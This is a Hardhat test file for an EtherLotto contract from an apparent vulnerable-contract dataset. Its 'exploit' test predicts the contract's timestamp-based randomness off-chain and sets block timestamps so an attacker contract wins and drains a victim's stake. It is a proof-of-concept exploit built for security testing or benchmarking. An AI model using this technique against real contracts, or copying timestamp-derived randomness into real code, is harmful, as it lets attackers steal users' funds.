const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

// Reproduce the contract's randomness off-chain to pick timestamps.
function randAt(t) {
  const h = ethers.solidityPackedKeccak256(["uint256"], [BigInt(t)]);
  return BigInt(h) % 2n;
}

// Find a timestamp >= start whose derived random equals `want` (0 => win, 1 => lose).
function findTs(start, want) {
  let t = BigInt(start);
  while (randAt(t) !== BigInt(want)) t++;
  return t;
}

async function nextTs(want) {
  const latest = await ethers.provider.getBlock("latest");
  const t = findTs(BigInt(latest.timestamp) + 1n, want);
  await network.provider.send("evm_setNextBlockTimestamp", [Number(t)]);
  return t;
}

describe("EtherLotto time_manipulation", function () {
  const lottoJson = JSON.parse(
    fs.readFileSync(
      path.join(
        __dirname,
        "../../artifacts/contracts/dataset/time_manipulation/ether_lotto.sol/EtherLotto.json"
      )
    )
  );

  async function deployLotto() {
    const F = await ethers.getContractFactory(lottoJson.abi, lottoJson.bytecode);
    const lotto = await F.deploy();
    await lotto.waitForDeployment();
    return lotto;
  }

  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const lotto = await deployLotto();

    const userBefore = await ethers.provider.getBalance(user.address);

    // Honest user plays the lottery as intended with the exact ticket price.
    const tx = await lotto.connect(user).play({ value: 10 });
    const rcpt = await tx.wait();

    // Transaction must not revert.
    expect(rcpt.status).to.equal(1);

    // After a single play the pot is either 0 (user won, jackpot paid out) or
    // 10 (user lost, ticket accumulated). Both are valid normal outcomes.
    const pot = await lotto.pot();
    expect(pot === 0n || pot === 10n).to.equal(true);

    // The user spent ether (ticket + gas, minus any payout), so balance drops.
    const userAfter = await ethers.provider.getBalance(user.address);
    expect(userAfter < userBefore).to.equal(true);
  });

  it("exploit", async function () {
    const [owner, victim] = await ethers.getSigners();
    const lotto = await deployLotto();
    const lottoAddr = await lotto.getAddress();

    // Deploy the attacker contract.
    const AF = await ethers.getContractFactory(
      "contracts/llm/ether_lotto_attack.sol:EtherLottoAttack"
    );
    const attacker = await AF.deploy(lottoAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    // 1) A victim plays at a timestamp that makes them LOSE; their 10 wei
    //    stays locked in the pot.
    await nextTs(1); // random == 1 -> lose
    await (await lotto.connect(victim).play({ value: 10 })).wait();
    expect(await lotto.pot()).to.equal(10n);

    // 2) The attacker exploits the predictable timestamp: it picks a block whose
    //    timestamp yields a guaranteed win and scoops the whole pot.
    await nextTs(0); // random == 0 -> win

    const invested = 10n;
    await (await attacker.attack({ value: invested })).wait();

    // Attacker ends up with more ether than it put in (it stole the victim's stake).
    const attackerBalance = await ethers.provider.getBalance(attackerAddr);
    expect(attackerBalance > invested).to.equal(true);

    // Specifically it won the full accumulated pot (20) minus the 1 wei fee = 19.
    expect(attackerBalance).to.equal(19n);

    // The pot has been drained.
    expect(await lotto.pot()).to.equal(0n);
  });
});
